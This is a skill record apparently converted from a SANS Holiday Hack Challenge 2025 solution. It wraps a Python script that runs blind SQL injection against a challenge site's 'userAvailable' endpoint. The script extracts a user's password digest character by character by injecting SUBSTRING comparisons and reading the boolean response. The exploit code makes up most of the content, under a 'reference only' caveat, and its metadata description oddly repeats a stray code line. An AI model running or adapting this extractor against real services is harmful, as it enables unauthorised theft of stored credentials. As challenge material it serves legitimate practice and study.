---
id: script-digest-extractor-96d5c6
name: digest extractor
description: charset = string.ascii_letters + string.digits + "_-{}[]():;,.!@#$%^&*?/\\|+="
category: misc
triggers: [digest extractor, miscellaneous, digest, extractor]
tools: [dig]
artifacts: [.json]
requires: [target]
auto: false
trusted: false
priority: 30
network: true
validation: imported
source_playbook: beta-j-sans-holiday-hack-challenge-2025-561c4e65dd39
source_type: script
version: 1.0.0
level: technique
depends_on: [misc-category-overview]
references: [skill:misc-category-overview]
created_at: 2026-12-20
updated_at: 2026-12-20
evaluation_status: unverified
---
# digest extractor

> Converted from a script record. **Reference only:** this is
> challenge-specific exploit or analysis code. Keep `auto: false`
> and `trusted: false` unless it is reviewed and tested against a
> fixture.

**Source:** `beta-j-sans-holiday-hack-challenge-2025-561c4e65dd39.json` (`TECH-4A6996D06FE9C69B`)
**Source validation:** `imported`

## When to use

- digest extractor
- miscellaneous

## Steps

### 1. Review the documented script

charset = string.ascii_letters + string.digits + "_-{}[]():;,.!@#$%^&*?/\\|+="

**Expected:** The script's inputs and assumptions match the target.

### 2. digest extractor

Run the documented digest extractor script with challenge-specific values.

```python
import requests
import string

BASE = "https://hhc25-smartgnomehack-prod.holidayhackchallenge.com/userAvailable"
USERNAME = "bruce"   # or "bruce"

#charset = string.ascii_letters + string.digits + "_-{}[]():;,.!@#$%^&*?/\\|+="
charset="0123456789abcdef-"
def test_payload(payload):
    r = requests.get(BASE, params={"username": payload})
    try:
        return r.json()
    except:
        return {}

def find_digest():
    digest = ""
    pos = 0

    while True:
        found_char = None
        for ch in charset:
            payload = f'{USERNAME}" AND SUBSTRING(c.digest,{pos},1)="{ch}" --'
            resp = test_payload(payload)

            if "available" in resp and resp["available"] == False:
                found_char = ch
                digest += ch
                print(f"[{pos}] = {ch}")
                break

        if not found_char:
            print("End of digest string.")
            break

        pos += 1

    return digest

dig = find_digest()
print("Digest =", dig)
```

**Expected:** The script produces the documented output or exploit result.

## Placeholders to review

`BASE`, `USERNAME`, `AND`, `SUBSTRING`

## Review checklist

- Replace challenge-specific paths, hostnames, hashes, and constants.
- Confirm the command works on a synthetic fixture.
- Set `auto: true` and `trusted: true` only after a successful test.
- Do not store live flags or credentials in this skill.
